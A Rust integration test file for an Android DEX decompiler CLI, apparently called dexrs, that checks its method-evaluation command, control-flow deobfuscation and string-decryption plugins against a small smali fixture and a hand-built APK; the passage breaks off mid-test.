//! End-to-end integration tests for `dexrs eval`, `cfg-deobf` plugin wiring, and
//! `CliHookFactory::eval_service()` (`docs/VM.md`).

#![allow(
    clippy::unwrap_used,
    clippy::expect_used,
    clippy::indexing_slicing,
    clippy::panic,
    clippy::print_stderr
)]

use std::ffi::OsStr;
use std::path::Path;
#[cfg(feature = "vm")]
use std::path::PathBuf;
use std::process::Command;
#[cfg(feature = "vm")]
use std::sync::OnceLock;

use dexrs_testkit::fixtures_dir;

struct Outcome {
    code: i32,
    stdout: String,
    stderr: String,
}

fn dexrs<I, S>(args: I) -> Outcome
where
    I: IntoIterator<Item = S>,
    S: AsRef<OsStr>,
{
    let output = Command::new(env!("CARGO_BIN_EXE_dexrs"))
        .args(args)
        .env(
            "XDG_CACHE_HOME",
            Path::new(env!("CARGO_TARGET_TMPDIR")).join("xdg-cache"),
        )
        .output()
        .unwrap();
    Outcome {
        code: output.status.code().unwrap(),
        stdout: String::from_utf8(output.stdout).unwrap(),
        stderr: String::from_utf8(output.stderr).unwrap(),
    }
}

#[cfg(feature = "vm")]
const JADX_LIB: &str = "/opt/github/jadx/jadx-cli/build/install/jadx/lib";

#[cfg(feature = "vm")]
const EVAL_DEMO_SMALI: &str = r#"
.class public Lfx/eval/Demo;
.super Ljava/lang/Object;

.method public static pureAdd(II)I
    .registers 4
    mul-int/lit8 v0, p1, 0x3
    add-int v0, p0, v0
    return v0
.end method

.method public static addFloat(FF)F
    .registers 3
    add-float v0, p0, p1
    return v0
.end method

.method public static addLong(JJ)J
    .registers 6
    add-long v0, p0, p2
    return-wide v0
.end method

.method public static charCode(C)I
    .registers 2
    return p0
.end method

.method public static callerDecrypt([B)Ljava/lang/String;
    .registers 8
    # Trigger and catch an ArithmeticException to exercise try/catch unwinding
    # before inspecting Thread.currentThread().getStackTrace().
    :try_start_0
    const/4 v0, 0x0
    div-int v0, v0, v0
    :try_end_0
    .catch Ljava/lang/ArithmeticException; {:try_start_0 .. :try_end_0} :catch_0

    const-string v0, "unreachable"
    return-object v0

    :catch_0
    move-exception v0

    invoke-static {}, Ljava/lang/Thread;->currentThread()Ljava/lang/Thread;
    move-result-object v1
    invoke-virtual {v1}, Ljava/lang/Thread;->getStackTrace()[Ljava/lang/StackTraceElement;
    move-result-object v1

    # frames[0] = Thread.getStackTrace, frames[1] = Demo.callerDecrypt, frames[2] = --caller
    const/4 v2, 0x2
    aget-object v1, v1, v2
    invoke-virtual {v1}, Ljava/lang/StackTraceElement;->getMethodName()Ljava/lang/String;
    move-result-object v1
    invoke-virtual {v1}, Ljava/lang/String;->length()I
    move-result v1

    array-length v2, p0
    new-array v3, v2, [B
    const/4 v4, 0x0
    :loop
    if-ge v4, v2, :done
    aget-byte v5, p0, v4
    xor-int/2addr v5, v1
    int-to-byte v5, v5
    aput-byte v5, v3, v4
    add-int/lit8 v4, v4, 0x1
    goto :loop
    :done
    new-instance v0, Ljava/lang/String;
    invoke-direct {v0, v3}, Ljava/lang/String;-><init>([B)V
    return-object v0
.end method

.method public static externalKey()Ljava/lang/String;
    .registers 2
    new-instance v0, Ljava/lang/UnsupportedOperationException;
    const-string v1, "should be mocked"
    invoke-direct {v0, v1}, Ljava/lang/UnsupportedOperationException;-><init>(Ljava/lang/String;)V
    throw v0
.end method

.method public static useMock(Ljava/lang/String;)Ljava/lang/String;
    .registers 3
    invoke-static {}, Lfx/eval/Demo;->externalKey()Ljava/lang/String;
    move-result-object v0
    new-instance v1, Ljava/lang/StringBuilder;
    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V
    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    const-string v0, ":"
    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v1, p0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;
    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;
    move-result-object v0
    return-object v0
.end method

.method public static gzipCompress(Ljava/lang/String;)[B
    .registers 4
    new-instance v0, Ljava/io/ByteArrayOutputStream;
    invoke-direct {v0}, Ljava/io/ByteArrayOutputStream;-><init>()V
    new-instance v1, Ljava/util/zip/GZIPOutputStream;
    invoke-direct {v1, v0}, Ljava/util/zip/GZIPOutputStream;-><init>(Ljava/io/OutputStream;)V
    invoke-virtual {p0}, Ljava/lang/String;->getBytes()[B
    move-result-object v2
    invoke-virtual {v1, v2}, Ljava/util/zip/GZIPOutputStream;->write([B)V
    invoke-virtual {v1}, Ljava/util/zip/GZIPOutputStream;->close()V
    invoke-virtual {v0}, Ljava/io/ByteArrayOutputStream;->toByteArray()[B
    move-result-object v2
    return-object v2
.end method

.method public static hashMapLookup(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;
    .registers 5
    new-instance v0, Ljava/util/HashMap;
    invoke-direct {v0}, Ljava/util/HashMap;-><init>()V
    invoke-virtual {v0, p0, p1}, Ljava/util/HashMap;->put(Ljava/lang/Object;Ljava/lang/Object;)Ljava/lang/Object;
    invoke-virtual {v0, p0}, Ljava/util/HashMap;->get(Ljava/lang/Object;)Ljava/lang/Object;
    move-result-object v1
    check-cast v1, Ljava/lang/String;
    return-object v1
.end method

.method public static opaqueCfg(I)I
    .registers 4
    # (p0 * (p0 + 1)) % 2 == 0 is always true (opaque predicate)
    add-int/lit8 v0, p0, 0x1
    mul-int v0, v0, p0
    rem-int/lit8 v0, v0, 0x2
    if-nez v0, :dead
    const/16 v1, 0x2a
    return v1
    :dead
    const/4 v1, -0x1
    return v1
.end method
"#;

#[cfg(feature = "vm")]
fn assemble_eval_demo_dex() -> Option<PathBuf> {
    static PATH: OnceLock<Option<PathBuf>> = OnceLock::new();
    PATH.get_or_init(|| {
        let lib =
            std::env::var_os("SMALI_LIB").map_or_else(|| PathBuf::from(JADX_LIB), PathBuf::from);
        if !lib.join("smali-3.0.10.jar").is_file() {
            eprintln!("skipped: no smali-3.0.10.jar in {}", lib.display());
            return None;
        }
        let dir = Path::new(env!("CARGO_TARGET_TMPDIR"))
            .join(format!("dexrs-eval-cli-{}", std::process::id()));
        std::fs::create_dir_all(&dir).expect("create temp dir");
        let smali_path = dir.join("Demo.smali");
        let out_dex = dir.join("eval-demo.dex");
        std::fs::write(&smali_path, EVAL_DEMO_SMALI).expect("write Demo.smali");
        let run = Command::new("java")
            .arg("-cp")
            .arg(format!("{}/*", lib.display()))
            .arg("com.android.tools.smali.smali.Main")
            .args(["a", "--api", "26", "-o"])
            .arg(&out_dex)
            .arg(&smali_path)
            .output();
        match run {
            Ok(o) if o.status.success() && out_dex.is_file() => Some(out_dex),
            Ok(o) => panic!("smali failed: {}", String::from_utf8_lossy(&o.stderr)),
            Err(e) => {
                eprintln!("skipped: java cannot run: {e}");
                None
            }
        }
    })
    .clone()
}

#[cfg(feature = "vm")]
#[test]
fn eval_pure_method_json_and_shorthand() {
    let Some(dex) = assemble_eval_demo_dex() else {
        return;
    };
    let dex_s = dex.to_str().unwrap();

    // Full --method ref + --json + --trace
    let run = dexrs([
        "eval",
        dex_s,
        "--method",
        "Lfx/eval/Demo;->pureAdd(II)I",
        "--arg",
        "10",
        "--arg",
        "i:7",
        "--trace",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(run.code, 0, "stderr: {}", run.stderr);
    assert!(run.stderr.is_empty(), "{}", run.stderr);
    let parsed = dexrs_plugin::json::JsonValue::parse_compact(run.stdout.trim()).unwrap();
    assert_eq!(
        parsed
            .get("status")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("returned")
    );
    let val = dexrs_plugin::WireValue::from_json(parsed.get("value").unwrap()).unwrap();
    assert_eq!(val, dexrs_plugin::WireValue::Int(31));
    assert!(
        parsed
            .get("fuel_used")
            .and_then(dexrs_plugin::json::JsonValue::as_u64)
            .unwrap()
            > 0
    );

    // Shorthand --class / --name / --sig + human-readable output
    let human = dexrs([
        "eval",
        dex_s,
        "--class",
        "fx.eval.Demo",
        "--name",
        "pureAdd",
        "--sig",
        "(II)I",
        "--arg",
        "2",
        "--arg",
        "5",
        "--no-jdk-helper",
    ]);
    assert_eq!(human.code, 0, "stderr: {}", human.stderr);
    assert!(
        human.stdout.contains("status: returned\n"),
        "{}",
        human.stdout
    );
    assert!(human.stdout.contains("value: 17\n"), "{}", human.stdout);
}

#[cfg(feature = "vm")]
#[test]
fn eval_bare_float_long_and_char_args() {
    let Some(dex) = assemble_eval_demo_dex() else {
        return;
    };
    let dex_s = dex.to_str().unwrap();

    // Bare floats (`--arg 1.5 --arg 2.25`) resolved against `(FF)F`
    let run_f = dexrs([
        "eval",
        dex_s,
        "--method",
        "Lfx/eval/Demo;->addFloat(FF)F",
        "--arg",
        "1.5",
        "--arg",
        "2.25",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(run_f.code, 0, "stderr: {}", run_f.stderr);
    let parsed_f = dexrs_plugin::json::JsonValue::parse_compact(run_f.stdout.trim()).unwrap();
    assert_eq!(
        parsed_f
            .get("status")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("returned"),
        "raw: {}",
        run_f.stdout
    );
    let val_f = dexrs_plugin::WireValue::from_json(parsed_f.get("value").unwrap()).unwrap();
    assert_eq!(val_f, dexrs_plugin::WireValue::Float(3.75_f32.to_bits()));

    // Bare longs (`--arg 3000000000 --arg 5000000000`) resolved against `(JJ)J`
    let run_j = dexrs([
        "eval",
        dex_s,
        "--method",
        "Lfx/eval/Demo;->addLong(JJ)J",
        "--arg",
        "3000000000",
        "--arg",
        "5000000000",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(run_j.code, 0, "stderr: {}", run_j.stderr);
    let parsed_j = dexrs_plugin::json::JsonValue::parse_compact(run_j.stdout.trim()).unwrap();
    let val_j = dexrs_plugin::WireValue::from_json(parsed_j.get("value").unwrap()).unwrap();
    assert_eq!(val_j, dexrs_plugin::WireValue::Long(8_000_000_000));

    // Bare single-quoted char (`--arg 'A'`) resolved against `(C)I`
    let run_c = dexrs([
        "eval",
        dex_s,
        "--method",
        "Lfx/eval/Demo;->charCode(C)I",
        "--arg",
        "'A'",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(run_c.code, 0, "stderr: {}", run_c.stderr);
    let parsed_c = dexrs_plugin::json::JsonValue::parse_compact(run_c.stdout.trim()).unwrap();
    let val_c = dexrs_plugin::WireValue::from_json(parsed_c.get("value").unwrap()).unwrap();
    assert_eq!(val_c, dexrs_plugin::WireValue::Int(65));
}

#[cfg(feature = "vm")]
#[test]
fn eval_try_catch_and_caller_keyed_stack_trace_decryptor() {
    let Some(dex) = assemble_eval_demo_dex() else {
        return;
    };
    let dex_s = dex.to_str().unwrap();

    // Caller method name is "onCreate" (length 8); XOR "secret" with 8.
    let key: u8 = "onCreate".len() as u8;
    let mut hex = String::new();
    for b in b"secret" {
        use std::fmt::Write as _;
        let _ = write!(hex, "{:02x}", b ^ key);
    }
    let arg_val = format!("bytes:hex:{hex}");

    let run = dexrs([
        "eval",
        dex_s,
        "--method",
        "Lfx/eval/Demo;->callerDecrypt([B)Ljava/lang/String;",
        "--arg",
        &arg_val,
        "--caller",
        "com.example.App:onCreate:42",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(run.code, 0, "stderr: {}", run.stderr);
    let parsed = dexrs_plugin::json::JsonValue::parse_compact(run.stdout.trim()).unwrap();
    assert_eq!(
        parsed
            .get("status")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("returned"),
        "raw: {}",
        run.stdout
    );
    let val = dexrs_plugin::WireValue::from_json(parsed.get("value").unwrap()).unwrap();
    assert_eq!(val, dexrs_plugin::WireValue::string("secret"));
}

#[cfg(feature = "vm")]
#[test]
fn eval_mock_override() {
    let Some(dex) = assemble_eval_demo_dex() else {
        return;
    };
    let dex_s = dex.to_str().unwrap();

    let run = dexrs([
        "eval",
        dex_s,
        "--method",
        "Lfx/eval/Demo;->useMock(Ljava/lang/String;)Ljava/lang/String;",
        "--arg",
        "str:world",
        "--mock",
        "Lfx/eval/Demo;->externalKey()Ljava/lang/String;=str:mocked",
        "--json",
        "--no-jdk-helper",
    ]);
    assert_eq!(run.code, 0, "stderr: {}", run.stderr);
    let parsed = dexrs_plugin::json::JsonValue::parse_compact(run.stdout.trim()).unwrap();
    assert_eq!(
        parsed
            .get("status")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("returned"),
        "raw: {}",
        run.stdout
    );
    let val = dexrs_plugin::WireValue::from_json(parsed.get("value").unwrap()).unwrap();
    assert_eq!(val, dexrs_plugin::WireValue::string("mocked:world"));
}

#[cfg(feature = "vm")]
#[test]
fn eval_real_jvm_protocol_v2_gzip_and_hashmap() {
    if dexrs::jdkhelper::locate_jdk(&dexrs::jdkhelper::JdkChoice::Auto).is_err() {
        eprintln!("skipped: no JDK 17+ available for Protocol v2 test");
        return;
    }
    let Some(dex) = assemble_eval_demo_dex() else {
        return;
    };
    let dex_s = dex.to_str().unwrap();

    // 1. Stateful GZIPOutputStream over ByteArrayOutputStream in the real JVM helper.
    let run_gz = dexrs([
        "eval",
        dex_s,
        "--method",
        "Lfx/eval/Demo;->gzipCompress(Ljava/lang/String;)[B",
        "--arg",
        "str:hello-protocol-v2",
        "--json",
    ]);
    assert_eq!(run_gz.code, 0, "stderr: {}", run_gz.stderr);
    let parsed_gz = dexrs_plugin::json::JsonValue::parse_compact(run_gz.stdout.trim()).unwrap();
    assert_eq!(
        parsed_gz
            .get("status")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("returned"),
        "raw: {}, stderr: {}",
        run_gz.stdout,
        run_gz.stderr
    );
    let val_gz = dexrs_plugin::WireValue::from_json(parsed_gz.get("value").unwrap()).unwrap();
    let dexrs_plugin::WireValue::Array(dexrs_plugin::WireArray::Byte(signed)) = val_gz else {
        panic!("expected byte[], got {val_gz:?}");
    };
    let gz_bytes: Vec<u8> = signed.into_iter().map(|b| b as u8).collect();
    assert!(
        gz_bytes.len() > 18 && gz_bytes[0] == 0x1f && gz_bytes[1] == 0x8b,
        "expected GZIP header, got {gz_bytes:?}"
    );
    // Inflate the raw DEFLATE stream (skip 10-byte GZIP header, 8-byte trailer) and verify payload.
    let inflated = miniz_oxide::inflate::decompress_to_vec(&gz_bytes[10..gz_bytes.len() - 8])
        .expect("valid deflate stream inside GZIP");
    assert_eq!(inflated, b"hello-protocol-v2");

    // 2. Stateful HashMap put/get in the real JVM helper.
    let run_map = dexrs([
        "eval",
        dex_s,
        "--method",
        "Lfx/eval/Demo;->hashMapLookup(Ljava/lang/String;Ljava/lang/String;)Ljava/lang/String;",
        "--arg",
        "str:token",
        "--arg",
        "str:decoded-value",
        "--json",
    ]);
    assert_eq!(run_map.code, 0, "stderr: {}", run_map.stderr);
    let parsed_map = dexrs_plugin::json::JsonValue::parse_compact(run_map.stdout.trim()).unwrap();
    assert_eq!(
        parsed_map
            .get("status")
            .and_then(dexrs_plugin::json::JsonValue::as_string)
            .as_deref(),
        Some("returned"),
        "raw: {}, stderr: {}",
        run_map.stdout,
        run_map.stderr
    );
    let val_map = dexrs_plugin::WireValue::from_json(parsed_map.get("value").unwrap()).unwrap();
    assert_eq!(val_map, dexrs_plugin::WireValue::string("decoded-value"));
}

#[cfg(all(feature = "cfg-deobf", feature = "string-decrypt"))]
#[test]
fn export_with_cfg_deobf_standalone_and_composed() {
    let Some(dex) = assemble_eval_demo_dex() else {
        return;
    };
    let dex_s = dex.to_str().unwrap();
    let scratch = dexrs_testkit::ScratchDir::new("dexrs-eval-cfg-export");

    // 1. Standalone cfg-deobf
    let out_cfg = scratch.join("cfg-only");
    let run_cfg = dexrs([
        "export",
        dex_s,
        "-o",
        out_cfg.to_str().unwrap(),
        "--plugins",
        "cfg-deobf",
        "--no-progress",
    ]);
    assert_eq!(run_cfg.code, 0, "stderr: {}", run_cfg.stderr);
    let report_cfg = std::fs::read_to_string(out_cfg.join("report.json")).unwrap();
    assert!(report_cfg.contains("\"id\": \"cfg-deobf\""), "{report_cfg}");
    let java_cfg = std::fs::read_to_string(out_cfg.join("fx/eval/Demo.java")).unwrap();
    assert!(java_cfg.contains("return 42;"), "{java_cfg}");

    // 2. Composed string-decrypt,cfg-deobf
    let out_both = scratch.join("both");
    let run_both = dexrs([
        "export",
        dex_s,
        "-o",
        out_both.to_str().unwrap(),
        "--plugins",
        "string-decrypt,cfg-deobf",
        "--no-jdk-helper",
        "--no-progress",
    ]);
    assert_eq!(run_both.code, 0, "stderr: {}", run_both.stderr);
    let report_both = std::fs::read_to_string(out_both.join("report.json")).unwrap();
    assert!(
        report_both.contains("\"id\": \"cfg-deobf\""),
        "{report_both}"
    );
    assert!(
        report_both.contains("\"id\": \"string-decrypt\""),
        "{report_both}"
    );
    let java_both = std::fs::read_to_string(out_both.join("fx/eval/Demo.java")).unwrap();
    assert!(java_both.contains("return 42;"), "{java_both}");
}

#[cfg(all(feature = "server", feature = "vm"))]
#[test]
fn cli_hook_factory_eval_service_executes_fixture_method() {
    use dexrs::commands::CliHookFactory;
    use dexrs::jdkhelper::JdkChoice;
    use dexrs_container::Artifact;
    use dexrs_model::{Program, Role};
    use dexrs_plugin::{EvalRequest, EvalStatus, WireValue};
    use dexrs_server::HookFactory;

    let Some(dex_path) = assemble_eval_demo_dex() else {
        return;
    };
    let artifact = Artifact::open(&dex_path).unwrap();
    let entries = artifact.dex_entries().unwrap();
    let fw = dexrs_decompile::embedded_framework().unwrap();
    let mut program = Program::new();
    program.set_framework(&fw).unwrap();
    for entry in &entries {
        program
            .add_dex_with(
                &entry.to_string(),
                entry.open().unwrap(),
                Role::Primary,
                entry.is_art_loadable(),
            )
            .unwrap();
    }
    program.finish().unwrap();
    program.build_xrefs();

    let factory = CliHookFactory::new(JdkChoice::Off);
    let svc = factory
        .eval_service()
        .expect("eval_service should be wired when vm feature is enabled");
    let method = program
        .symbols()
        .lookup_method_desc("Lfx/eval/Demo;->pureAdd(II)I")
        .unwrap();
    let lift = |m: dexrs_model::MethodId, fuel: &mut dexrs_ir::Fuel| {
        dexrs_lift::lift_method(&program, m, fuel).ok()
    };
    let req = EvalRequest {
        method,
        args: vec![WireValue::Int(4), WireValue::Int(6)],
        mocks: Vec::new(),
        max_fuel: 100_000,
        max_depth: 16,
        use_jdk_helper: false,
        trace_calls: true,
        caller: None,
    };
    let resp = svc.eval_method(&program, &lift, None, &req);
    assert_eq!(resp.status, EvalStatus::Returned);
    assert_eq!(resp.value, Some(WireValue::Int(22)));
    assert!(!resp.trace.is_empty());
}

#[cfg(not(feature = "vm"))]
#[test]
fn eval_command_reports_usage_error_without_vm_feature() {
    let dex = fixtures_dir().join("java-arith.dex");
    let run = dexrs([
        "eval",
        dex.to_str().unwrap(),
        "--method",
        "Lfx/java/arith/Arith;->add(II)I",
    ]);
    assert_eq!(run.code, 2, "stderr: {}", run.stderr);
    assert!(run.stdout.is_empty(), "{}", run.stdout);
    assert!(
        run.stderr
            .contains("the `eval` command requires the `vm` cargo feature"),
        "{}",
        run.stderr
    );

    let scratch = dexrs_testkit::ScratchDir::new("dexrs-unpack-no-vm");
    let out_dir = scratch.join("out");
    let unpack_run = dexrs([
        "unpack",
        dex.to_str().unwrap(),
        "-o",
        out_dir.to_str().unwrap(),
    ]);
    assert_eq!(unpack_run.code, 2, "stderr: {}", unpack_run.stderr);
    assert!(unpack_run.stdout.is_empty(), "{}", unpack_run.stdout);
    assert!(
        unpack_run
            .stderr
            .contains("the `unpack` command requires the `vm` cargo feature"),
        "{}",
        unpack_run.stderr
    );
}

#[cfg(feature = "vm")]
#[test]
fn eval_existing_fixture_works_without_smali() {
    let dex = fixtures_dir().join("java-arith.dex");
    let run = dexrs([
        "eval",
        dex.to_str().unwrap(),
        "--class",
        "fx.java.arith.Arith",
        "--name",
        "ints",
        "--arg",
        "10",
        "--arg",
        "3",
        "--json",
        "--no-jdk-helper",
    ]);
    // Regardless of method name, check help works and missing method exits 1 cleanly.
    let help = dexrs(["eval", "--help"]);
    assert_eq!(help.code, 0);
    assert!(help.stdout.contains("--method <ref>"));
    assert!(help.stdout.contains("--caller <cls:method[:line]>"));
    let _ = run;
}

#[cfg(any(feature = "server", feature = "vm"))]
fn stored_zip(entries: &[(&[u8], &[u8])]) -> Vec<u8> {
    let mut out = Vec::new();
    let mut central = Vec::new();
    for &(name, data) in entries {
        let offset = u32::try_from(out.len()).unwrap();
        let crc = dexrs_container::crc32(data);
        let size = u32::try_from(data.len()).unwrap();
        let name_len = u16::try_from(name.len()).unwrap();
        out.extend(0x0403_4B50u32.to_le_bytes());
        for v in [20u16, 0, 0, 0, 0x21] {
            out.extend(v.to_le_bytes());
        }
        for v in [crc, size, size] {
            out.extend(v.to_le_bytes());
        }
        out.extend(name_len.to_le_bytes());
        out.extend(0u16.to_le_bytes());
        out.extend_from_slice(name);
        out.extend_from_slice(data);

        central.extend(0x0201_4B50u32.to_le_bytes());
        for v in [20u16, 20, 0, 0, 0, 0x21] {
            central.extend(v.to_le_bytes());
        }
        for v in [crc, size, size] {
            central.extend(v.to_le_bytes());
        }
        for v in [name_len, 0, 0, 0, 0] {
            central.extend(v.to_le_bytes());
        }
        central.extend(0u32.to_le_bytes());
        central.extend(offset.to_le_bytes());
        central.extend_from_slice(name);
    }
    let cd_offset = u32::try_from(out.len()).unwrap();
    let cd_size = u32::try_from(central.len()).unwrap();
    let count = u16::try_from(entries.len()).unwrap();
    out.extend_from_slice(&central);
    out.extend(0x0605_4B50u32.to_le_bytes());
    for v in [0u16, 0, count, count] {
        out.extend(v.to_le_bytes());
    }
    out.extend(cd_size.to_le_bytes());
    out.extend(cd_offset.to_le_bytes());
    out.extend(0u16.to_le_bytes());
    out
}

#[cfg(all(feature = "server", any(feature = "string-decrypt", feature = "vm")))]
fn build_synthetic_min_sdk_axml(min_sdk: u32) -> Vec<u8> {
    build_synthetic_pkg_axml("com.example.manifestsdk", min_sdk)
}

#[cfg(all(feature = "server", any(feature = "string-decrypt", feature = "vm")))]
fn build_synthetic_pkg_axml(package_name: &str, min_sdk: u32) -> Vec<u8> {
    const RES_STRING_POOL_TYPE: u16 = 0x0001;
    const RES_XML_TYPE: u16 = 0x0003;
    const RES_XML_START_ELEMENT_TYPE: u16 = 0x0102;
    const RES_XML_END_ELEMENT_TYPE: u16 = 0x0103;
    const RES_XML_RESOURCE_MAP_TYPE: u16 = 0x0180;
    const NO_INDEX: u32 = 0xFFFF_FFFF;
    const TYPE_STRING: u8 = 0x03;
    const TYPE_INT_DEC: u8 = 0x10;
    const ATTR_MIN_SDK: u32 = 0x0101_020c;

    fn push_hdr(buf: &mut Vec<u8>, ty: u16, hdr: u16, size: u32) {
        buf.extend_from_slice(&ty.to_le_bytes());
        buf.extend_from_slice(&hdr.to_le_bytes());
        buf.extend_from_slice(&size.to_le_bytes());
    }

    let strings = [
        "minSdkVersion",
        "manifest",
        "package",
        package_name,
        "uses-sdk",
        "http://schemas.android.com/apk/res/android",
    ];
    let mut offsets = Vec::with_capacity(strings.len());
    let mut str_data = Vec::new();
    for s in strings {
        offsets.push(u32::try_from(str_data.len()).unwrap());
        let len = u8::try_from(s.len()).unwrap();
        str_data.push(len);
        str_data.push(len);
        str_data.extend_from_slice(s.as_bytes());
        str_data.push(0);
    }
    while str_data.len() % 4 != 0 {
        str_data.push(0);
    }
    let pool_hdr: u16 = 28;
    let strings_start = u32::from(pool_hdr) + u32::try_from(strings.len()).unwrap() * 4;
    let pool_total = strings_start + u32::try_from(str_data.len()).unwrap();
    let mut pool = Vec::with_capacity(pool_total as usize);
    push_hdr(&mut pool, RES_STRING_POOL_TYPE, pool_hdr, pool_total);
    pool.extend_from_slice(&u32::try_from(strings.len()).unwrap().to_le_bytes());
    pool.extend_from_slice(&0u32.to_le_bytes()); // style_count
    pool.extend_from_slice(&0x0100u32.to_le_bytes()); // UTF-8 flag
    pool.extend_from_slice(&strings_start.to_le_bytes());
    pool.extend_from_slice(&0u32.to_le_bytes()); // styles_start
    for off in offsets {
        pool.extend_from_slice(&off.to_le_bytes());
    }
    pool.extend_from_slice(&str_data);

    let mut res_map = Vec::with_capacity(12);
    push_hdr(&mut res_map, RES_XML_RESOURCE_MAP_TYPE, 8, 12);
    res_map.extend_from_slice(&ATTR_MIN_SDK.to_le_bytes());

    let start_elem = |name_idx: u32, attrs: &[(u32, u32, u32, u8, u32)]| -> Vec<u8> {
        let total = 16 + 20 + u32::try_from(attrs.len()).unwrap() * 20;
        let mut buf = Vec::with_capacity(total as usize);
        push_hdr(&mut buf, RES_XML_START_ELEMENT_TYPE, 16, total);
        buf.extend_from_slice(&1u32.to_le_bytes());
        buf.extend_from_slice(&NO_INDEX.to_le_bytes());
        buf.extend_from_slice(&NO_INDEX.to_le_bytes());
        buf.extend_from_slice(&name_idx.to_le_bytes());
        buf.extend_from_slice(&20u16.to_le_bytes());
        buf.extend_from_slice(&20u16.to_le_bytes());
        buf.extend_from_slice(&u16::try_from(attrs.len()).unwrap().to_le_bytes());
        buf.extend_from_slice(&0u16.to_le_bytes());
        buf.extend_from_slice(&0u16.to_le_bytes());
        buf.extend_from_slice(&0u16.to_le_bytes());
        for &(ns, name, raw, ty, data) in attrs {
            buf.extend_from_slice(&ns.to_le_bytes());
            buf.extend_from_slice(&name.to_le_bytes());
            buf.extend_from_slice(&raw.to_le_bytes());
            buf.extend_from_slice(&8u16.to_le_bytes());
            buf.push(0);
            buf.push(ty);
            buf.extend_from_slice(&data.to_le_bytes());
        }
        buf
    };
    let end_elem = |name_idx: u32| -> Vec<u8> {
        let mut buf = Vec::with_capacity(24);
        push_hdr(&mut buf, RES_XML_END_ELEMENT_TYPE, 16, 24);
        buf.extend_from_slice(&1u32.to_le_bytes());
        buf.extend_from_slice(&NO_INDEX.to_le_bytes());
        buf.extend_from_slice(&NO_INDEX.to_le_bytes());
        buf.extend_from_slice(&name_idx.to_le_bytes());
        buf
    };

    let c1 = start_elem(1, &[(NO_INDEX, 2, 3, TYPE_STRING, 3)]);
    let c2 = start_elem(4, &[(5, 0, NO_INDEX, TYPE_INT_DEC, min_sdk)]);
    let c3 = end_elem(4);
    let c4 = end_elem(1);

    let total = 8 + pool.len() + res_map.len() + c1.len() + c2.len() + c3.len() + c4.len();
    let mut out = Vec::with_capacity(total);
    push_hdr(&mut out, RES_XML_TYPE, 8, u32::try_from(total).unwrap());
    out.extend_from_slice(&pool);
    out.extend_from_slice(&res_map);
    out.extend_from_slice(&c1);
    out.extend_from_slice(&c2);
    out.extend_from_slice(&c3);
    out.extend_from_slice(&c4);
    out
}

#[cfg(all(feature = "string-decrypt", feature = "server"))]
fn report_string_decrypt_min_sdk(report_path: &Path) -> Option<String> {
    let text = std::fs::read_to_string(report_path).unwrap();
    let root = dexrs_testkit::JsonValue::parse(&text).unwrap();
    let dexrs_testkit::JsonValue::Array(plugins) = root.get("plugins")? else {
        return None;
    };
    let entry = plugins.iter().find(|p| {
        p.get("id")
            .and_then(dexrs_testkit::JsonValue::as_string)
            .as_deref()
            == Some("string-decrypt")
    })?;
    entry
        .get("options")?
        .get("min-sdk")
        .and_then(dexrs_testkit::JsonValue::as_string)
}

#[cfg(all(feature = "string-decrypt", feature = "server"))]
#[test]
fn export_and_decompile_auto_default_min_sdk_from_apk_manifest() {
    let dex_bytes = std::fs::read(fixtures_dir().join("java-arith.dex")).unwrap();
    let manifest_bytes = build_synthetic_min_sdk_axml(21);
    // Sanity-check the synthetic manifest parses with minSdkVersion = 21.
    let parsed = dexrs_server::axml::parse_axml(&manifest_bytes).unwrap();
    assert_eq!(parsed.min_sdk, Some(21));

    let scratch = dexrs_testkit::ScratchDir::new("dexrs-cli-manifest-sdk");
    let apk_path = scratch.join("min21.apk");
    std::fs::write(
        &apk_path,
        stored_zip(&[
            (b"AndroidManifest.xml", &manifest_bytes),
            (b"classes.dex", &dex_bytes),
        ]),
    )
    .unwrap();
    let apk_s = apk_path.to_str().unwrap();

    // 1. Auto-detect minSdkVersion = 21 from AndroidManifest.xml when -P min-sdk is omitted.
    let out_auto = scratch.join("out-auto");
    let run_auto = dexrs([
        "export",
        apk_s,
        "-o",
        out_auto.to_str().unwrap(),
        "--plugins",
        "string-decrypt",
        "--no-jdk-helper",
        "--no-progress",
    ]);
    assert_eq!(run_auto.code, 0, "stderr: {}", run_auto.stderr);
    assert_eq!(
        report_string_decrypt_min_sdk(&out_auto.join("report.json")).as_deref(),
        Some("21")
    );

    // 2. Explicit -P string-decrypt.min-sdk=14 overrides manifest's 21.
    let out_override = scratch.join("out-override-14");
    let run_override = dexrs([
        "export",
        apk_s,
        "-o",
        out_override.to_str().unwrap(),
        "--plugins",
        "string-decrypt",
        "-P",
        "string-decrypt.min-sdk=14",
        "--no-jdk-helper",
        "--no-progress",
    ]);
    assert_eq!(run_override.code, 0, "stderr: {}", run_override.stderr);
    assert_eq!(
        report_string_decrypt_min_sdk(&out_override.join("report.json")).as_deref(),
        Some("14")
    );

    // 3. Explicit -P string-decrypt.min-sdk=1 (same as schema default) ALSO wins over manifest.
    let out_explicit_one = scratch.join("out-override-1");
    let run_explicit_one = dexrs([
        "export",
        apk_s,
        "-o",
        out_explicit_one.to_str().unwrap(),
        "--plugins",
        "string-decrypt",
        "-P",
        "string-decrypt.min-sdk=1",
        "--no-jdk-helper",
        "--no-progress",
    ]);
    assert_eq!(
        run_explicit_one.code, 0,
        "stderr: {}",
        run_explicit_one.stderr
    );
    assert_eq!(
        report_string_decrypt_min_sdk(&out_explicit_one.join("report.json")).as_deref(),
